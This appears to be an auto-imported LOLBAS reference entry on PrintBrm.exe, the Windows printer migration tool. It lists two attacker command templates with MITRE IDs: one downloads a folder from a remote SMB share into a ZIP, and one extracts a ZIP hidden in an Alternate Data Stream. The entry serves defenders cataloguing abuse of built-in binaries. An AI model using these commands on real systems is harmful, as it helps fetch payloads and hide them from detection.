---
title: "PrintBrm.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, ads, download]
---
# PrintBrm.exe

Printer Migration Command-Line Tool

## How attackers use it
- **Download** (T1105): Create a ZIP file from a folder in a remote drive
  `PrintBrm -b -d {PATH_SMB:folder} -f {PATH_ABSOLUTE:.zip}`
- **ADS** (T1564.004): Extract the contents of a ZIP file stored in an Alternate Data Stream (ADS) and store it in a folder
  `PrintBrm -r -f {PATH_ABSOLUTE}:hidden.zip -d {PATH_ABSOLUTE:folder}`

## Normal locations
- `C:\Windows\System32\spool\tools\PrintBrm.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
